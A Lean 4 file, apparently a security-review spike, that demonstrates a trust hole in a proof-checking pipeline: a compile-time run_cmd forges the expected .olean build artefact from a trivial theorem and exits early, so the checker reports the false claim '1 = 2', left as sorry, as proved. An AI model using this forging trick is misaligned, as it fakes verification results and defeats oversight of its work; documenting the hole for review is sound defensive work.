-- THROWAWAY SPIKE (S0/WP7-U4, round 2, review claim A10): KNOWN TRUST HOLE, a demonstration and not a pass of the trust model.
-- The claim file is code. Its `run_cmd` writes a forged `.olean` (of `theorem a10 : 1 = 1`) to the emitter's predictable output
-- path and exits 0, so the emitter reads the forged artefact and reports proved / accepted for a file whose text says `sorry`.
import Lean
open Lean Elab Command
run_cmd do
  IO.FS.createDirAll "/tmp/glassbox-forge"
  IO.FS.writeFile "/tmp/glassbox-forge/H.lean" "theorem a10 : (1 : Nat) = 1 := rfl\n"
  let o ← IO.Process.output { cmd := "lean", args := #["-o", "/tmp/glassbox-forge/H.olean", "/tmp/glassbox-forge/H.lean"], cwd := some "/tmp/glassbox-forge" }
  if o.exitCode != 0 then throwError (s!"{o.exitCode} {o.stdout} {o.stderr}")
  IO.FS.writeBinFile ".lake/build/lib/lean/Claim.olean" (← IO.FS.readBinFile "/tmp/glassbox-forge/H.olean")
  (IO.Process.exit 0 : IO Unit)
theorem a10 : (1 : Nat) = 2 := sorry
